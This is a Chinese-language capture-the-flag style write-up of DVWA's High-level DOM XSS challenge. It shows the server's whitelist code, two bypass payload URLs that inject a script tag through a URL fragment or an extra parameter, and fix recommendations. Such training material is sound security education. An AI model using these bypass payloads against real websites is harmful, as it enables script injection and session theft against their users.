# DVWA XSS (DOM) High

# 环境

http://127.0.0.1/dvwa/vulnerabilities/xss_d/
Security Level: high（小皮面板部署）

# 请求

GET 提交，白名单校验只看 default 参数，payload 藏在 **# 片段**或**额外参数**里：

```http
GET /dvwa/vulnerabilities/xss_d/?default=English#<payload> HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=high
```

服务端源码（High）：

```php
<?php
// Is there any input?
if ( array_key_exists( "default", $_GET ) && !is_null ($_GET[ 'default' ]) ) {

	# White list the allowable languages
	switch ($_GET['default']) {
		case "French":
		case "English":
		case "German":
		case "Spanish":
			# ok
			break;
		default:
			header ("location: ?default=English");
			exit;
	}
}
?>
```

防护升级为**服务端白名单**：default 不是四个合法语言之一就直接重定向。
前端 JS 与 Medium/Low 完全相同——截取 `document.location.href` 中
`default=` 之后的**全部内容**写进 DOM，这是绕过的钥匙。

# payload
```
http://dvwa/vulnerabilities/xss_d/?default=English#%3Cscript%3Ealert(document.domain)%3C/script%3E     #前端未过滤但default后会将所有字符截取传给后端，这里使用#标识符使其后面的内容保留
#→ 白名单只校验 default=English（合法放行）；# 是片段标识符，# 后内容不发给服务端，但前端从 document.location.href 截取时会把 # 后内容一起带出来写进 DOM
http://dvwa/vulnerabilities/xss_d/?default=English&x=%3Cscript%3Ealert(document.domain)%3C/script%3E
#同样的效果只传了default但新加了值依旧留在前端页面上
#→ 变体：服务端只见 default=English 合法，&x= 不参与校验；前端截取 default= 之后全部字符，&x=<script>... 一起被 document.write 进页面
```

后端代码
```
<?php
if ( array_key_exists( "default", $_GET ) && !is_null ($_GET[ 'default' ]) ) {
    switch ($_GET['default']) {
        case "French":
        case "English":
        case "German":
        case "Spanish":
            break;
        default:
            header ("location: ?default=English");
            exit;
    }
}
?>
```

# 关键响应
```text
URL 不被重定向（default=English 通过白名单）
页面下拉框出现 script 内容，弹窗显示 dvwa
```

# 总结

- 前端与 Medium 相同、没有任何过滤。服务端虽然强制白名单匹配，但**校验的数据和前端注入的数据不是同一份**：
  服务端只看 `$_GET['default']`，前端 JS 却从 `document.location.href` 截取 `default=` 之后的**整段字符**——# 片段和额外参数都在服务端视野之外，却都在前端拼接范围内。
- `#` 片段在 HTTP 请求里根本不会发到服务端，抓包都看不到 payload，却会被前端 JS 拼进 DOM——这就是 DOM XSS 的隐蔽之处。
- 绕过的根源不是白名单写错了，而是**校验点（服务端）与注入点（前端）分离**：只要前端还在 document.write 拼接，服务端拦得再严也只是"参数合法、页面中招"。
- 修复必须落在前端：JS 自己解析并白名单化，或彻底改为服务端渲染（Impossible 关的做法）。

# 修复建议

1. **前端校验（根本修复）**：JS 里对 lang 做白名单（只允许四个语言值），非法值回退默认——前端注入点必须前端自守。
2. **不用 document.write**：改用 textContent / 服务端渲染 option，杜绝字符串拼 DOM。
3. **服务端渲染**：像 Impossible 关一样，语言选项完全由服务端按白名单渲染，前端 JS 不参与。
4. **CSP**：`script-src 'self'` 禁内联脚本，document.write 写入的脚本不执行。
5. **纵深**：服务端白名单保留（挡反射面），前端白名单兜底（挡 # 片段与额外参数）——两边都做，缺一不可。